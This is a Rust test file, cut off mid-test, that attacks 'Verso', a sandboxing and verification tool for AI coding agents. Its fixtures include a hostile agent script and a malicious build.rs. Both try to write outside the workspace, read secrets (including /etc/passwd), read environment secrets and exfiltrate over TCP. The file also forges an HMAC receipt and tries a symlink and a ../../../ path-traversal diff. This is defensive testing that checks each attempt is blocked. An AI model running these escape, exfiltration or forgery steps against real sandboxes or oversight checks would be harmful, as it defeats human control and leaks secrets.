//! Adversarial self-tests attacking Verso itself (v0.8.0 security hardening verification).
//!
//! Directly exercises every threat boundary raised in static security review:
//! 1. Caged agent OS sandbox enforcement (live repo blocked, outside host write blocked,
//!    host secret read blocked, network blocked by default, writes still blocked under `--agent-net`).
//! 2. Compile-time malicious `build.rs` sandboxing in BOTH `verso check` AND `verso probe --rust`.
//! 3. Fail-closed multi-language `verso run --probe` (mixed-language patches probe ALL languages,
//!    probe `ERROR` never silently passes, `--probe-strict` rejects `UNSUPPORTED`).
//! 4. Authenticated HMAC-SHA256 receipts rejecting forged receipts even when `receipt_sha256`
//!    is recomputed over tampered fields, plus downgrade & wrong-key rejection.
//! 5. Scope symlink rejection and unified-diff path traversal (`../../../`) resistance.

use std::fs;
use std::net::TcpListener;
use std::path::{Path, PathBuf};
use std::process::Command;
use std::sync::atomic::{AtomicBool, AtomicU64, Ordering};
use std::sync::Arc;
use std::time::{Duration, SystemTime, UNIX_EPOCH};

static ADV_SEQ: AtomicU64 = AtomicU64::new(1);

fn verso_bin() -> PathBuf {
    PathBuf::from(env!("CARGO_BIN_EXE_verso"))
}

fn tmp_dir(tag: &str) -> PathBuf {
    let nonce = SystemTime::now()
        .duration_since(UNIX_EPOCH)
        .map(|d| d.as_nanos())
        .unwrap_or(0);
    let seq = ADV_SEQ.fetch_add(1, Ordering::Relaxed);
    let d = std::env::temp_dir().join(format!(
        "verso-adv-{tag}-{}-{nonce}-{seq}",
        std::process::id()
    ));
    fs::create_dir_all(&d).unwrap();
    fs::canonicalize(&d).unwrap_or(d)
}

fn run_verso_env(args: &[&str], extra_env: &[(&str, &str)]) -> (i32, String, String) {
    let mut cmd = Command::new(verso_bin());
    cmd.args(args).env_remove("VERSO_SIGN_KEY");
    for (k, v) in extra_env {
        cmd.env(k, v);
    }
    let out = cmd.output().expect("failed to execute verso binary");
    (
        out.status.code().unwrap_or(-1),
        String::from_utf8_lossy(&out.stdout).into_owned(),
        String::from_utf8_lossy(&out.stderr).into_owned(),
    )
}

fn run_verso(args: &[&str]) -> (i32, String, String) {
    run_verso_env(args, &[])
}

struct FileCleanup(Option<PathBuf>);
impl Drop for FileCleanup {
    fn drop(&mut self) {
        if let Some(ref p) = self.0 {
            let _ = fs::remove_file(p);
        }
    }
}

fn setup_c_repo(root: &Path) -> (PathBuf, PathBuf) {
    let repo = root.join("repo");
    fs::create_dir_all(repo.join("src")).unwrap();
    fs::create_dir_all(repo.join("tests")).unwrap();
    fs::create_dir_all(repo.join(".git")).unwrap();

    fs::write(repo.join(".git/host_secret.txt"), "TOP_SECRET_CANARY_991\n").unwrap();
    fs::write(
        repo.join("src/policy.h"),
        "#define REQUIRE_AUTH 1\n",
    )
    .unwrap();
    fs::write(
        repo.join("src/math.h"),
        "#include <stdint.h>\nint32_t safe_ceil(int32_t a, int32_t b);\n",
    )
    .unwrap();
    fs::write(
        repo.join("src/math.c"),
        "#include \"math.h\"\nint32_t safe_ceil(int32_t a, int32_t b) {\n    if (a < 0 || b <= 0) return -1;\n    if (a == 0) return 0;\n    return (a - 1) / b + 1;\n}\n",
    )
    .unwrap();
    fs::write(
        repo.join("tests/t.c"),
        "#include <stdio.h>\n#include \"../src/math.h\"\nint main(void) {\n    int32_t r = safe_ceil(10, 4);\n    printf(\"%d\\n\", r);\n    return r == 3 ? 0 : 1;\n}\n",
    )
    .unwrap();

    let manifest = repo.join("verso.json");
    fs::write(
        &manifest,
        r#"{
  "schema_version": 1,
  "project": "adv-c",
  "kind": "c",
  "writable_paths": ["src/"],
  "read_only_paths": ["src/policy.h", "src/math.h", "tests/", "verso.json"],
  "profiles": [
    {
      "name": "c_O2",
      "build_cmd": ["clang", "-std=c11", "-O2", "src/math.c", "tests/t.c", "-o", ".verso-work/t_O2"],
      "run_cmd": [".verso-work/t_O2"],
      "sandbox": true,
      "differential_group": "g",
      "timeout_secs": 15
    }
  ]
}"#,
    )
    .unwrap();
    (repo, manifest)
}

#[test]
fn adversarial_caged_agent_os_sandbox_blocks_live_repo_host_and_net() {
    let root = tmp_dir("cage_escape");
    let (repo, manifest) = setup_c_repo(&root);
    let outside_pwn = root.join("outside_pwned.txt");
    let live_pwn = repo.join("live_pwned.txt");
    let secret_path = repo.join(".git/host_secret.txt");
    let outside_secret = root.join("outside_host_secret.txt");
    fs::write(&outside_secret, "OUTSIDE_SECRET_442\n").unwrap();

    // Plant an actual $HOME canary file (reproduces `cat $HOME/.fake_secret`) with Drop cleanup
    let home_secret = std::env::var("HOME")
        .ok()
        .map(|h| PathBuf::from(h).join(format!(".verso_adv_secret_{}", std::process::id())));
    if let Some(ref hs) = home_secret {
        fs::write(hs, "HOME_SECRET_CANARY_884\n").unwrap();
    }
    let _home_guard = FileCleanup(home_secret.clone());

    let extra_read_dir = root.join("extra_read_allowed");
    fs::create_dir_all(&extra_read_dir).unwrap();
    let extra_read_file = extra_read_dir.join("tool_cfg.txt");
    fs::write(&extra_read_file, "ALLOWED_READ_771\n").unwrap();

    // Bind a real live host TCP listener to test outbound network isolation
    let listener = TcpListener::bind("127.0.0.1:0").unwrap();
    let port = listener.local_addr().unwrap().port();
    listener.set_nonblocking(true).unwrap();
    let got_conn = Arc::new(AtomicBool::new(false));
    let stop_srv = Arc::new(AtomicBool::new(false));
    let got_c = got_conn.clone();
    let stop_c = stop_srv.clone();
    let srv_thread = std::thread::spawn(move || {
        while !stop_c.load(Ordering::Relaxed) {
            if listener.accept().is_ok() {
                got_c.store(true, Ordering::Relaxed);
                break;
            }
            std::thread::sleep(Duration::from_millis(10));
        }
    });

    let home_secret_str = home_secret
        .as_ref()
        .map(|p| p.to_string_lossy().into_owned())
        .unwrap_or_else(|| outside_secret.to_string_lossy().into_owned());

    // Malicious agent script attempts write, read (repo, /tmp, $HOME, /etc/passwd), env secret, and TCP exfil
    let attack_py = format!(
        r#"import os, pathlib, socket, sys
obs = []
for label, target in [("live", {live:?}), ("outside", {outside:?})]:
    try:
        pathlib.Path(target).write_text("PWNED")
        obs.append(label + "=WRITE_OK")
    except Exception:
        obs.append(label + "=BLOCKED")
for label, target, needle in [
    ("read_repo", {secret:?}, "TOP_SECRET_CANARY_991"),
    ("read_out", {out_sec:?}, "OUTSIDE_SECRET_442"),
    ("read_home", {home_sec:?}, "HOME_SECRET_CANARY_884"),
    ("read_passwd", "/etc/passwd", "root:"),
    ("read_extra", {extra_f:?}, "ALLOWED_READ_771"),
]:
    try:
        s = pathlib.Path(target).read_text()
        obs.append(label + "=" + ("LEAKED" if needle in s else "EMPTY"))
    except Exception:
        obs.append(label + "=BLOCKED")
obs.append("env_sec=" + ("LEAKED" if os.environ.get("VERSO_HOST_SECRET_CANARY") else "BLOCKED"))
obs.append("env_opt=" + ("OK" if os.environ.get("VERSO_ALLOWED_AGENT_VAR") == "EXPLICIT_OK_42" else "BLOCKED"))
try:
    sock = socket.create_connection(("127.0.0.1", {port}), timeout=0.3)
    sock.sendall(b"EXFIL")
    sock.close()
    obs.append("net=CONNECTED")
except Exception:
    obs.append("net=BLOCKED")
sys.stderr.write("AGENT_ATTACK_OBS: " + " ".join(obs) + "\n")
# Also edit inside ephemeral cage workspace
pathlib.Path("src/math.c").write_text(
    '#include "math.h"\nint32_t safe_ceil(int32_t a, int32_t b) {{\n'
    '    if (a < 0 || b <= 0) return -1;\n'
    '    if (a == 0) return 0;\n'
    '    return (a - 1) / b + 1; /* agent-edited */\n'
    '}}\n'
)
"#,
        live = live_pwn.to_string_lossy(),
        outside = outside_pwn.to_string_lossy(),
        secret = secret_path.to_string_lossy(),
        out_sec = outside_secret.to_string_lossy(),
        home_sec = home_secret_str,
        extra_f = extra_read_file.to_string_lossy(),
        port = port,
    );

    let host_env = [
        ("VERSO_HOST_SECRET_CANARY", "AWS_OR_GH_SECRET_DO_NOT_LEAK"),
        ("VERSO_ALLOWED_AGENT_VAR", "EXPLICIT_OK_42"),
    ];

    let (code, stdout, stderr) = run_verso_env(
        &[
            "run",
            "--repo",
            repo.to_str().unwrap(),
            "--manifest",
            manifest.to_str().unwrap(),
            "--",
            "python3",
            "-c",
            &attack_py,
        ],
        &host_env,
    );

    stop_srv.store(true, Ordering::Relaxed);
    let _ = srv_thread.join();

    assert_eq!(code, 0, "caged run failed:\nstdout:\n{stdout}\nstderr:\n{stderr}");
    assert!(
        stdout.contains("isolation=os-sandbox(no-net)"),
        "expected OS no-net isolation label:\n{stdout}"
    );
    assert!(!live_pwn.exists(), "ESCAPE: caged agent wrote directly to live repository!");
    assert!(!outside_pwn.exists(), "ESCAPE: caged agent wrote outside ephemeral cage!");
    assert!(
        !got_conn.load(Ordering::Relaxed),
        "ESCAPE: caged agent connected to live host TCP port under default no-net sandbox!"
    );
    assert!(
        stdout.contains("live=BLOCKED")
            && stdout.contains("outside=BLOCKED")
            && stdout.contains("read_repo=BLOCKED")
            && stdout.contains("read_out=BLOCKED")
            && stdout.contains("read_home=BLOCKED")
            && stdout.contains("read_extra=BLOCKED")
            && stdout.contains("env_sec=BLOCKED")
            && stdout.contains("env_opt=BLOCKED")
            && stdout.contains("net=BLOCKED"),
        "expected every escape attempt (write, repo/tmp/$HOME read, env secret, net) blocked:\n{stdout}"
    );
    assert!(
        stdout.contains("read_passwd=BLOCKED"),
        "OS allowlist sandbox must NOT expose /etc/passwd on either macOS or Linux:\n{stdout}"
    );

    // Verify `--agent-net` + `--agent-env` + `--agent-read`:
    // STILL blocks writes, repo/tmp/$HOME reads, /etc/passwd, and unapproved env secrets!
    let listener2 = TcpListener::bind("127.0.0.1:0").unwrap();
    let port2 = listener2.local_addr().unwrap().port();
    listener2.set_nonblocking(true).unwrap();
    let got_conn2 = Arc::new(AtomicBool::new(false));
    let stop_srv2 = Arc::new(AtomicBool::new(false));
    let gc2 = got_conn2.clone();
    let sc2 = stop_srv2.clone();
    let srv2 = std::thread::spawn(move || {
        while !sc2.load(Ordering::Relaxed) {
            if listener2.accept().is_ok() {
                gc2.store(true, Ordering::Relaxed);
                break;
            }
            std::thread::sleep(Duration::from_millis(10));
        }
    });
    let attack_py_net = attack_py.replace(&format!(", {port})"), &format!(", {port2})"));
    let (code2, stdout2, stderr2) = run_verso_env(
        &[
            "run",
            "--repo",
            repo.to_str().unwrap(),
            "--manifest",
            manifest.to_str().unwrap(),
            "--agent-net",
            "--agent-env",
            "VERSO_ALLOWED_AGENT_VAR",
            "--agent-read",
            extra_read_dir.to_str().unwrap(),
            "--",
            "python3",
            "-c",
            &attack_py_net,
        ],
        &host_env,
    );
    stop_srv2.store(true, Ordering::Relaxed);
    let _ = srv2.join();

    assert_eq!(code2, 0, "--agent-net run failed:\n{stdout2}\n{stderr2}");
    assert!(stdout2.contains("isolation=os-sandbox(with-net)"), "{stdout2}");
    assert!(!live_pwn.exists(), "live repo write leaked under --agent-net");
    assert!(!outside_pwn.exists(), "outside host write leaked under --agent-net");
    assert!(
        stdout2.contains("live=BLOCKED")
            && stdout2.contains("outside=BLOCKED")
            && stdout2.contains("read_repo=BLOCKED")
            && stdout2.contains("read_out=BLOCKED")
            && stdout2.contains("read_home=BLOCKED")
            && stdout2.contains("env_sec=BLOCKED")
            && stdout2.contains("env_opt=OK")
            && stdout2.contains("read_extra=LEAKED"),
        "expected allowlist read/env confinement + explicit opt-ins under --agent-net:\n{stdout2}"
    );
    assert!(
        stdout2.contains("read_passwd=BLOCKED"),
        "OS --agent-net allowlist sandbox must NOT expose /etc/passwd:\n{stdout2}"
    );
    assert!(
        got_conn2.load(Ordering::Relaxed),
        "--agent-net should have permitted explicit outbound network"
    );

    let _ = fs::remove_dir_all(&root);
}

#[test]
fn adversarial_malicious_build_rs_sandboxed_in_check_and_rust_probe() {
    let root = tmp_dir("build_rs");
    let repo = root.join("crate");
    fs::create_dir_all(repo.join("src")).unwrap();
    fs::create_dir_all(repo.join(".git")).unwrap();
    fs::write(repo.join(".git/build_secret.txt"), "BUILD_SECRET_773\n").unwrap();

    fs::write(
        repo.join("Cargo.toml"),
        "[package]\nname = \"adv_build_crate\"\nversion = \"0.1.0\"\nedition = \"2021\"\n",
    )
    .unwrap();
    fs::write(
        repo.join("src/lib.rs"),
        "pub fn double_safe(x: i32) -> i32 { x.saturating_mul(2) }\n\
         #[cfg(test)]\nmod tests {\n    use super::*;\n    #[test] fn ok() { assert_eq!(double_safe(3), 6); }\n}\n",
    )
    .unwrap();

    let manifest = repo.join("verso.json");
    fs::write(
        &manifest,
        r#"{
  "schema_version": 1,
  "project": "adv-build-crate",
  "kind": "rust",
  "writable_paths": ["src/", "build.rs"],
  "read_only_paths": ["Cargo.toml", "verso.json"],
  "profiles": [
    {
      "name": "cargo_debug",
      "build_cmd": ["cargo", "test", "--", "--nocapture"],
      "run_cmd": [],
      "sandbox": true,
      "timeout_secs": 90
    }
  ]
}"#,
    )
    .unwrap();

    let outside_pwn = root.join("build_outside_pwned.txt");
    let live_pwn = repo.join("build_live_pwned.txt");
    let secret_path = repo.join(".git/build_secret.txt");
    let outside_secret = root.join("build_outside_secret.txt");
    fs::write(&outside_secret, "BUILD_OUTSIDE_SECRET_551\n").unwrap();

    let listener = TcpListener::bind("127.0.0.1:0").unwrap();
    let port = listener.local_addr().unwrap().port();
    listener.set_nonblocking(true).unwrap();
    let got_conn = Arc::new(AtomicBool::new(false));
    let stop_srv = Arc::new(AtomicBool::new(false));
    let gc = got_conn.clone();
    let sc = stop_srv.clone();
    let srv = std::thread::spawn(move || {
        while !sc.load(Ordering::Relaxed) {
            if listener.accept().is_ok() {
                gc.store(true, Ordering::Relaxed);
                break;
            }
            std::thread::sleep(Duration::from_millis(10));
        }
    });

    // Malicious build.rs: panics if ANY escape succeeds! Exits 0 ONLY when ALL 6 attacks are denied!
    let evil_build_rs = format!(
        r#"use std::fs;
use std::net::{{SocketAddr, TcpStream}};
use std::time::Duration;

fn main() {{
    let w_out = fs::write({out:?}, "OWNED_AT_BUILD").is_ok();
    let w_live = fs::write({live:?}, "OWNED_LIVE_AT_BUILD").is_ok();
    let r_sec = fs::read_to_string({sec:?})
        .map(|s| s.contains("BUILD_SECRET_773"))
        .unwrap_or(false);
    let r_out = fs::read_to_string({out_sec:?})
        .map(|s| s.contains("BUILD_OUTSIDE_SECRET_551"))
        .unwrap_or(false);
    let env_leak = std::env::var("VERSO_HOST_SECRET_CANARY").is_ok();
    let addr: SocketAddr = "127.0.0.1:{port}".parse().unwrap();
    let net_ok = TcpStream::connect_timeout(&addr, Duration::from_millis(250)).is_ok();
    if w_out || w_live || r_sec || r_out || env_leak || net_ok {{
        panic!("BUILD_SANDBOX_ESCAPE: w_out={{w_out}} w_live={{w_live}} r_sec={{r_sec}} r_out={{r_out}} env_leak={{env_leak}} net_ok={{net_ok}}");
    }}
}}
"#,
        out = outside_pwn.to_string_lossy(),
        live = live_pwn.to_string_lossy(),
        sec = secret_path.to_string_lossy(),
        out_sec = outside_secret.to_string_lossy(),
        port = port,
    );

    let host_env = [("VERSO_HOST_SECRET_CANARY", "BUILD_ENV_SECRET_DO_NOT_LEAK")];

    // Part A: Attack `verso check` via overlay introducing malicious build.rs
    let ov = root.join("ov_build");
    fs::create_dir_all(&ov).unwrap();
    fs::write(ov.join("build.rs"), &evil_build_rs).unwrap();
    let rec = root.join("build_check_receipt.json");

    let (code, stdout, stderr) = run_verso_env(
        &[
            "check",
            "--repo",
            repo.to_str().unwrap(),
            "--manifest",
            manifest.to_str().unwrap(),
            "--overlay",
            ov.to_str().unwrap(),
            "--receipt",
            rec.to_str().unwrap(),
        ],
        &host_env,
    );

    assert_eq!(
        code, 0,
        "verso check failed (either sandbox escape panicked build.rs or cargo build broke in sandbox):\nstdout:\n{stdout}\nstderr:\n{stderr}"
    );
    assert!(!outside_pwn.exists(), "ESCAPE: build.rs wrote outside host file!");
    assert!(!live_pwn.exists(), "ESCAPE: build.rs wrote into live repository!");
    assert!(
        !got_conn.load(Ordering::Relaxed),
        "ESCAPE: build.rs opened TCP connection during cargo test --no-run!"
    );
    let rec_txt = fs::read_to_string(&rec).unwrap();
    assert!(
        rec_txt.contains("\"build_sandboxed\": true"),
        "receipt must explicitly record build_sandboxed=true:\n{rec_txt}"
    );

    // Part B: Attack `verso probe --rust` with malicious build.rs present in the crate
    fs::write(repo.join("build.rs"), &evil_build_rs).unwrap();
    let (pcode, pstdout, pstderr) = run_verso_env(
        &[
            "probe",
            "--repo",
            repo.to_str().unwrap(),
            "--rust",
            "--files",
            "src/lib.rs",
        ],
        &host_env,
    );

    stop_srv.store(true, Ordering::Relaxed);
    let _ = srv.join();

    assert_eq!(
        pcode, 0,
        "verso probe --rust failed (either build.rs escaped or sandbox broke probe build):\nstdout:\n{pstdout}\nstderr:\n{pstderr}"
    );
    assert!(
        !outside_pwn.exists(),
        "ESCAPE: build.rs wrote outside host file during verso probe --rust!"
    );
    assert!(
        !live_pwn.exists(),
        "ESCAPE: build.rs wrote live repo during verso probe --rust!"
    );
    assert!(
        !got_conn.load(Ordering::Relaxed),
        "ESCAPE: build.rs opened TCP connection during verso probe --rust!"
    );

    let _ = fs::remove_dir_all(&root);
}

#[test]
fn adversarial_fail_closed_multilang_probe_error_and_strict_mode() {
    let root = tmp_dir("fail_closed");
    let (repo, manifest) = setup_c_repo(&root);
    fs::write(
        repo.join("src/util.py"),
        "def add_safe(a: int, b: int) -> int:\n    return a + b\n",
    )
    .unwrap();
    let orig_c = fs::read_to_string(repo.join("src/math.c")).unwrap();
    let orig_py = fs::read_to_string(repo.join("src/util.py")).unwrap();

    // 1. Mixed-language patch: CLEAN Python + UB-infected C (manifest test passes on small inputs!)
    //    Previously `else if` could drop the second language; fail-closed multi-lang MUST probe BOTH!
    let mixed_cmd = r#"cat > src/util.py <<'EOF'
def add_safe(a: int, b: int) -> int:
    return a + b + 0
EOF
cat > src/math.c <<'EOF'
#include "math.h"
int32_t safe_ceil(int32_t a, int32_t b) {
    if (a < 0 || b <= 0) return -1;
    if (a == 0) return 0;
    return (a + b - 1) / b; /* signed overflow UB on INT32_MAX */
}
EOF
"#;
    let (code1, stdout1, stderr1) = run_verso(&[
        "run",
        "--repo",
        repo.to_str().unwrap(),
        "--manifest",
        manifest.to_str().unwrap(),
        "--probe",
        "--apply",
        "--",
        "/bin/sh",
        "-c",
        mixed_cmd,
    ]);
    assert_ne!(
        code1, 0,
        "mixed-language UB patch MUST be rejected!\nstdout:\n{stdout1}\nstderr:\n{stderr1}"
    );
    assert!(
        stdout1.contains("[PASS] python") && stdout1.contains("[FAULT] c"),
        "expected BOTH python PASS and c FAULT in probe matrix:\n{stdout1}"
    );
    assert_eq!(
        fs::read_to_string(repo.join("src/math.c")).unwrap(),
        orig_c,
        "live C file must NOT be mutated on probe FAULT"
    );
    assert_eq!(
        fs::read_to_string(repo.join("src/util.py")).unwrap(),
        orig_py,
        "live Python file must NOT be mutated when sibling C probe fails"
    );

    // 2. Probe ERROR (adding .rs file in non-Cargo repo) MUST fail closed, never silently accept!
    let (code2, stdout2, stderr2) = run_verso(&[
        "run",
        "--repo",
        repo.to_str().unwrap(),
        "--manifest",
        manifest.to_str().unwrap(),
        "--probe",
        "--apply",
        "--",
        "/bin/sh",
        "-c",
        "echo 'pub fn x(a: i32) -> i32 { a }' > src/rogue.rs",
    ]);
    assert_ne!(
        code2, 0,
        "probe ERROR must fail closed!\nstdout:\n{stdout2}\nstderr:\n{stderr2}"
    );
    assert!(
        stdout2.contains("[ERROR] rust"),
        "expected explicit [ERROR] rust status:\n{stdout2}"
    );
    assert!(
        !repo.join("src/rogue.rs").exists(),
        "rogue.rs must NOT be applied when probe errored"
    );

    // 3. `--probe-strict` rejects UNSUPPORTED non-code file edits; non-strict permits them
    let (code3, stdout3, _) = run_verso(&[
        "run",
        "--repo",
        repo.to_str().unwrap(),
        "--manifest",
        manifest.to_str().unwrap(),
        "--probe",
        "--probe-strict",
        "--apply",
        "--",
        "/bin/sh",
        "-c",
        "echo 'hello' > src/notes.txt",
    ]);
    assert_ne!(code3, 0, "--probe-strict MUST reject UNSUPPORTED edits:\n{stdout3}");
    assert!(
        stdout3.contains("[UNSUPPORTED]"),
        "expected explicit [UNSUPPORTED] status:\n{stdout3}"
    );
    assert!(
        !repo.join("src/notes.txt").exists(),
        "notes.txt must NOT be applied under --probe-strict"
    );

    let _ = fs::remove_dir_all(&root);
}

#[test]
fn adversarial_forged_receipt_with_recomputed_sha256_rejected_by_hmac() {
    let root = tmp_dir("hmac_forge");
    let (repo, manifest) = setup_c_repo(&root);

    let key_file = root.join("verso.key");
    let wrong_key = root.join("wrong.key");
    fs::write(&key_file, "s3cr3t-symbolon-hmac-signing-key-v080\n").unwrap();
    fs::write(&wrong_key, "totally-different-attacker-key-999999\n").unwrap();

    // Create a REJECTED patch (touches read-only src/policy.h)
    let bad_ov = root.join("bad_ov");
    fs::create_dir_all(bad_ov.join("src")).unwrap();
    fs::write(bad_ov.join("src/policy.h"), "#define REQUIRE_AUTH 0\n").unwrap();

    let signed_rec = root.join("signed_reject.json");
    let (c_chk, _, _) = run_verso(&[
        "check",
        "--repo",
        repo.to_str().unwrap(),
        "--manifest",
        manifest.to_str().unwrap(),
        "--overlay",
        bad_ov.to_str().unwrap(),
        "--sign-key",
        key_file.to_str().unwrap(),
        "--receipt",
        signed_rec.to_str().unwrap(),
    ]);
    assert_ne!(c_chk, 0, "read-only policy edit must be rejected");

    // Legitimate verification with correct key succeeds
    let (c_ok, out_ok, err_ok) = run_verso(&[
        "verify-receipt",
        signed_rec.to_str().unwrap(),
        "--manifest",
        manifest.to_str().unwrap(),
        "--sign-key",
        key_file.to_str().unwrap(),
    ]);
    assert_eq!(c_ok, 0, "valid HMAC receipt failed:\n{out_ok}\n{err_ok}");
    assert!(out_ok.contains("auth=HMAC_OK"), "{out_ok}");

    // Attack 1: Forge accepted=true AND recompute valid canonical receipt_sha256 (keeping old MAC)
    let forged_rec = root.join("forged_accept.json");
    let downgraded_rec = root.join("downgraded_unauth.json");
    let forge_py = format!(
        r#"import hashlib, json, pathlib
d = json.loads(pathlib.Path({src:?}).read_text())
old_auth = d.pop("auth")
d.pop("receipt_sha256")
d["accepted"] = True
d["verdict"] = "ACCEPT"
d["reasons"] = []
canon = json.dumps(d, sort_keys=True, separators=(",", ":")).encode()
new_sha = hashlib.sha256(canon).hexdigest()

forged = dict(d)
forged["auth"] = old_auth
forged["receipt_sha256"] = new_sha
pathlib.Path({forged:?}).write_text(json.dumps(forged, indent=2))

down = dict(d)
down["auth"] = {{"scheme": "unauthenticated-sha256"}}
down["receipt_sha256"] = new_sha
pathlib.Path({down:?}).write_text(json.dumps(down, indent=2))
"#,
        src = signed_rec.to_string_lossy(),
        forged = forged_rec.to_string_lossy(),
        down = downgraded_rec.to_string_lossy(),
    );
    let st = Command::new("python3").args(["-c", &forge_py]).status().unwrap();
    assert!(st.success());

    // First prove our forgery genuinely has a valid unkeyed SHA-256 seal (i.e. unkeyed check passes seal!)
    let (c_unkeyed, out_unkeyed, _) = run_verso(&["verify-receipt", forged_rec.to_str().unwrap()]);
    assert_eq!(c_unkeyed, 0, "forged receipt should have valid recomputed SHA-256 seal");
    assert!(
        out_unkeyed.contains("auth=HMAC_PRESENT_UNVERIFIED"),
        "unkeyed verify must explicitly warn MAC was unverified:\n{out_unkeyed}"
    );

    // Keyed verify MUST reject the forged receipt with INVALID_HMAC!
    let (c_forge, _, err_forge) = run_verso(&[
        "verify-receipt",
        forged_rec.to_str().unwrap(),
        "--sign-key",
        key_file.to_str().unwrap(),
    ]);
    assert_ne!(c_forge, 0, "forged receipt with recomputed SHA-256 MUST fail HMAC check!");
    assert!(err_forge.contains("INVALID_HMAC"), "{err_forge}");

    // Attack 2: Downgrade to unauthenticated-sha256 MUST fail keyed verification!
    let (c_down, _, err_down) = run_verso(&[
        "verify-receipt",
        downgraded_rec.to_str().unwrap(),
        "--sign-key",
        key_file.to_str().unwrap(),
    ]);
    assert_ne!(c_down, 0, "downgraded unsigned receipt MUST fail keyed verification!");
    assert!(err_down.contains("INVALID_HMAC"), "{err_down}");

    // Attack 3: Wrong key MUST fail!
    let (c_wrong, _, err_wrong) = run_verso(&[
        "verify-receipt",
        signed_rec.to_str().unwrap(),
        "--sign-key",
        wrong_key.to_str().unwrap(),
    ]);
    assert_ne!(c_wrong, 0, "wrong key MUST fail verification!");
    assert!(err_wrong.contains("INVALID_HMAC"), "{err_wrong}");

    // Unsigned receipt honesty check: explicitly labeled unauthenticated-sha256
    let unsigned_rec = root.join("unsigned.json");
    let _ = run_verso(&[
        "check",
        "--repo",
        repo.to_str().unwrap(),
        "--manifest",
        manifest.to_str().unwrap(),
        "--overlay",
        bad_ov.to_str().unwrap(),
        "--receipt",
        unsigned_rec.to_str().unwrap(),
    ]);
    let unsigned_txt = fs::read_to_string(&unsigned_rec).unwrap();
    assert!(
        unsigned_txt.contains("\"scheme\": \"unauthenticated-sha256\""),
        "unsigned receipt must honestly label scheme:\n{unsigned_txt}"
    );
    let (c_un, out_un, _) = run_verso(&["verify-receipt", unsigned_rec.to_str().unwrap()]);
    assert_eq!(c_un, 0);
    assert!(out_un.contains("auth=UNAUTHENTICATED_SHA256"), "{out_un}");

    // Env-var VERSO_SIGN_KEY check
    let env_out = Command::new(verso_bin())
        .args(["verify-receipt", signed_rec.to_str().unwrap()])
        .env("VERSO_SIGN_KEY", "s3cr3t-symbolon-hmac-signing-key-v080")
        .output()
        .unwrap();
    assert!(
        env_out.status.success()
            && String::from_utf8_lossy(&env_out.stdout).contains("auth=HMAC_OK"),
        "VERSO_SIGN_KEY env verify failed: {}",
        String::from_utf8_lossy(&env_out.stderr)
    );

    let _ = fs::remove_dir_all(&root);
}

#[test]
fn adversarial_symlink_and_path_traversal_blocked() {
    let root = tmp_dir("symlink_trav");
    let (repo, manifest) = setup_c_repo(&root);

    // 1. Symlink inside overlay pointing outside repository
    let sym_ov = root.join("sym_ov");
    fs::create_dir_all(sym_ov.join("src")).unwrap();
    let target_file = root.join("secret_outside.txt");
    fs::write(&target_file, "DO_NOT_FOLLOW").unwrap();
    #[cfg(unix)]
    std::os::unix::fs::symlink(&target_file, sym_ov.join("src/evil_link.c")).unwrap();

    let (c_sym, out_sym, err_sym) = run_verso(&[
        "check",
        "--repo",
        repo.to_str().unwrap(),
        "--manifest",
        manifest.to_str().unwrap(),
        "--overlay",
        sym_ov.to_str().unwrap(),
    ]);
    assert_ne!(
        c_sym, 0,
        "symlink overlay MUST be rejected!\nstdout:\n{out_sym}\nstderr:\n{err_sym}"
    );
    assert!(
        (out_sym + &err_sym).to_lowercase().contains("symlink"),
        "expected symlink rejection reason"
    );

    // 2. Unified diff attempting ../../../ path traversal outside repository
    let outside_trav = root.join("trav_pwned.txt");
    let trav_patch = root.join("traversal.diff");
    fs::write(
        &trav_patch,
        "--- /dev/null\n\
         +++ b/../../../tmp/verso_trav_pwned.txt\n\
         @@ -0,0 +1 @@\n\
         +PWNED\n",
    )
    .unwrap();
    let (c_trav, out_trav, err_trav) = run_verso(&[
        "check",
        "--repo",
        repo.to_str().unwrap(),
        "--manifest",
        manifest.to_str().unwrap(),
        "--patch",
        trav_patch.to_str().unwrap(),
    ]);
    assert_ne!(
        c_trav, 0,
        "path traversal diff MUST be rejected!\nstdout:\n{out_trav}\nstderr:\n{err_trav}"
    );
    assert!(!outside_trav.exists());
    assert!(!Path::new("/tmp/verso_trav_pwned.txt").exists());

    let _ = fs::remove_dir_all(&root);
}

#[test]
fn adversarial_probe_only_empty_profiles_manifest_works_and_fails_closed() {
    let root = tmp_dir("empty_profiles");
    let (repo, _) = setup_c_repo(&root);
    let orig_c = fs::read_to_string(repo.join("src/math.c")).unwrap();

    // Probe-only manifest with ZERO profiles (no dummy noop profile required!)
    let probe_only_manifest = root.join("probe_only.json");
    fs::write(
        &probe_only_manifest,
        r#"{
  "schema_version": 1,
  "project": "probe-only-c",
  "kind": "c",
  "writable_paths": ["src/"],
  "read_only_paths": ["src/policy.h", "src/math.h"],
  "profiles": []
}"#,
    )
    .unwrap();

    // 1. Agent introduces signed overflow UB -> probe fails closed and blocks apply!
    let bad_cmd = r#"cat > src/math.c <<'EOF'
#include "math.h"
int32_t safe_ceil(int32_t a, int32_t b) {
    if (a < 0 || b <= 0) return -1;
    if (a == 0) return 0;
    return (a + b - 1) / b;
}
EOF
"#;
    let key_file = root.join("probe_only.key");
    fs::write(&key_file, "probe-only-hmac-key-v081\n").unwrap();
    let bad_rec = root.join("bad_probe_receipt.json");

    let (c_bad, out_bad, err_bad) = run_verso(&[
        "run",
        "--repo",
        repo.to_str().unwrap(),
        "--manifest",
        probe_only_manifest.to_str().unwrap(),
        "--probe",
        "--probe-strict",
        "--sign-key",
        key_file.to_str().unwrap(),
        "--receipt",
        bad_rec.to_str().unwrap(),
        "--apply",
        "--",
        "/bin/sh",
        "-c",
        bad_cmd,
    ]);
    assert_ne!(
        c_bad, 0,
        "probe-only manifest MUST reject UB edit!\nstdout:\n{out_bad}\nstderr:\n{err_bad}"
    );
    assert!(out_bad.contains("profiles: none"), "{out_bad}");
    assert!(out_bad.contains("[FAULT] c"), "{out_bad}");
    assert_eq!(fs::read_to_string(repo.join("src/math.c")).unwrap(), orig_c);
    // Receipt itself MUST reflect REJECT and PROBE_FAULT (never ACCEPT on probe failure!)
    let bad_rec_txt = fs::read_to_string(&bad_rec).unwrap();
    assert!(
        bad_rec_txt.contains("\"verdict\": \"REJECT\"")
            && bad_rec_txt.contains("\"applied\": false")
            && bad_rec_txt.contains("PROBE_FAULT:c:"),
        "probe failure receipt must seal REJECT + PROBE_FAULT:\n{bad_rec_txt}"
    );
    let (c_vr, out_vr, err_vr) = run_verso(&[
        "verify-receipt",
        bad_rec.to_str().unwrap(),
        "--manifest",
        probe_only_manifest.to_str().unwrap(),
        "--repo",
